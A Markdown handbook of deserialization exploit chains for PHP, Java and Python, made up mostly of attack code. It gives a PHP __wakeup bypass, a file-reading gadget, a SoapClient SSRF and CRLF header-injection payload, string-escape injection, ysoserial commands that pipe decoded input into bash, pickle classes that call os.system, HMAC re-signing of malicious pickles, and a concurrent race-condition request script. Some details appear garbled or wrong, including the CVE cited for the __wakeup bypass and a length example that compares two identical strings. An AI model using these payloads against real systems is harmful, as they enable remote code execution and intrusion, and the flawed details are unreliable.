# Deserialization Exploit Chain Handbook

## PHP Deserialization

### Basic Concepts
```php
// serialize
$s = serialize($obj);  // O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:5:"super";}

// Deserialization
$obj = unserialize($s);

// Magic method invocation chain
__construct() → __wakeup() → __destruct()
__toString() → __call() → __get()
```

### Common Utilization Chains

#### 1. Bypassing the __wakeup method (CVE-2017-12944 / PHP <7.4)
```php
// When the number of attributes exceeds the actual number of attributes, the `__wakeup` method is not executed.
O:4:"User":2:{...}   // normal
O:4:"User":3:{...}   // Bypassing __wakeup (number of attributes: 3> actual number: 2)
```

#### 2. __toString trigger
```php
class FileViewer {
    public $filename;
    function __toString() {
        return file_get_contents($this->filename);
    }
}
// Structure: O:10: "FileViewer":1:{s:8: "filename";s:8: "flag.php";}
```

#### 3. SoapClient CRLF Injection (SSRF)
```php
$target = "http://internal-service/";
$client = new SoapClient(null, array(
    'uri' => "http://attacker/",
    'location' => $target,
    'user_agent' => "Attacker\r\nX-Forwarded-For: 127.0.0.1\r\nCookie: session=admin",
));
// Triggering SSRF + CRLF header injection after serialization
echo urlencode(serialize($client));
```

#### 4. Manipulation of PHP Serialization Length
```
// Leveraging variations in string length
// s:5: "admin" (5 bytes) vs s:5: "admin" (the length may differ after modification)
// Truncate or inject by modifying the length value of the serialized string.
```

### PHP Deserialization String Escape Sequences

**Increase Escape**(lengthens after filtering):
```
// Filtering: "x" → "xx" (1 → 2; an additional 1 byte is added at each occurrence)
// Injection: Enter the following in thecontrolledattribute: "";}O:4: ""; "Evil":1:{s:4: "cmd"; s:6: "whoami";}
// Calculate how many "x" characters are needed to make up for the length difference.
```

**reduction in escape rate**(shortened after filtering):
```
// Filtering: "xx" → "x" (2 → 1; each occurrence reduces the length by 1 byte)
// Use the reduction in length to "swallow" the subsequent serialized string.
```

## Java Deserialization

### Common Gadgets

| Gadget Chain | Affected Components | Command Execution |
|-----------|---------|---------|
| CommonsCollections1-7 | Apache Commons Collections | Runtime.exec |
| CommonsBeanutils1 | Commons Beanutils | TemplatesImpl |
| Spring1 | Spring Framework | JdkDynamicProxy |
| Groovy1 | Groovy | MethodClosure |
| JBossInvoker | JBoss | InvokerTransformer |
| ROME | ROME | ObjectInstantiator |

###test method
```
# Check common ports/paths
/invoker/readonly
/jmx-console/
/web-console/
/jbossws/
```

### Common ysoserial payloads
```bash
java -jar ysoserial.jar CommonsCollections5 "cmd" > payload.bin
java -jar ysoserial.jar CommonsCollections6 "bash -c {echo,BASE64}|{base64,-d}|bash" > payload.bin
```

## Python Deserialization

### pickle deserialization RCE
```python
import pickle
import os

class Evil(object):
    def __reduce__(self):
        return (os.system, ('id',))

payload = pickle.dumps(Evil())
# Send the payload to the target.
```

### Signature Bypassing
```python
# If the target uses HMAC signatures
# 1. Obtain the signing key (potentially through information leakage)
# 2. Construct a malicious pickle and resign it.
import hmac, hashlib
secret = b'secret_key'
payload = pickle.dumps(Evil())
signature = hmac.new(secret, payload, hashlib.sha256).hexdigest()
```

### Alternative to __reduce__
```python
# Using __setstate__
class Evil:
    def __setstate__(self, state):
        os.system('id')
```

## Exploitation of Race Conditions

```python
import requests
import threading

def exploit():
    # The time window between deserialization and validation
    r = requests.post(url, data=payload)
    
# Concurrent transmission
threads = [threading.Thread(target=exploit) for _ in range(50)]
for t in threads:
    t.start()
for t in threads:
    t.join()
```
